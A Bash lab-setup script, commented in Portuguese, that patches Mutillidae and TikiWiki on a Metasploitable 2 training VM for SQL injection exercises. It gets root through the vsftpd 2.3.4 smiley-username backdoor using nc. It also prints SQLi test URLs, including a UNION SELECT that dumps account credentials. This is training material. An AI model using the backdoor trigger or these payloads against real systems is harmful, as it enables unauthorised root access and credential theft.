#!/bin/bash
# Ajusta, na VM Metasploitable 2, dois sites que vêm mal configurados de fábrica,
# para que os testes de SQL Injection do roteiro funcionem:
#   - Mutillidae: config.inc aponta para o banco 'metasploit' (sem tabela accounts);
#                 troca para 'owasp10', onde fica a tabela de credenciais.
#   - TikiWiki:   db/local.php usa a senha 'root', mas o MySQL root tem senha vazia;
#                 deixa a senha em branco para o app conectar e o SQLi error-based aparecer.
#
# Executa no HOST (macOS). Usa o backdoor do vsftpd 2.3.4 (porta 6200) para obter root,
# já que é o acesso mais direto nesta VM de laboratório. É idempotente.
# Uso: bash scripts/corrigir_sites_metasploitable.sh
set -uo pipefail
RHOST="${RHOST:-127.0.0.1}"; FTP="${FTP:-2121}"; SH="${SH:-6200}"

root_cmd() { # abre o backdoor e roda o comando como root
  printf 'USER fix:)\r\nPASS fix\r\n' | nc -w5 "$RHOST" "$FTP" >/dev/null 2>&1
  sleep 1
  printf '%s\nexit\n' "$1" | nc -w10 "$RHOST" "$SH" 2>&1
}

echo "[*] Mutillidae: apontando o banco para owasp10..."
root_cmd "sed -i \"s/\\\$dbname = 'metasploit'/\\\$dbname = 'owasp10'/\" /var/www/mutillidae/config.inc; grep dbname /var/www/mutillidae/config.inc"

echo "[*] TikiWiki: zerando a senha do MySQL no db/local.php..."
root_cmd "sed -i \"s/\\\$pass_tiki='root'/\\\$pass_tiki=''/\" /var/www/tikiwiki/db/local.php; grep pass_tiki /var/www/tikiwiki/db/local.php"

echo "[OK] Sites ajustados. Teste:"
echo "  Mutillidae: http://127.0.0.1:8081/mutillidae/index.php?page=user-info.php&username=' UNION SELECT 1,concat(username,0x3a,password),3,4,5 FROM owasp10.accounts-- -&password=x&user-info-php-submit-button=View+Account+Details"
echo "  TikiWiki:   http://127.0.0.1:8081/tikiwiki/tiki-listpages.php?find='&search=find&sort_mode=1"
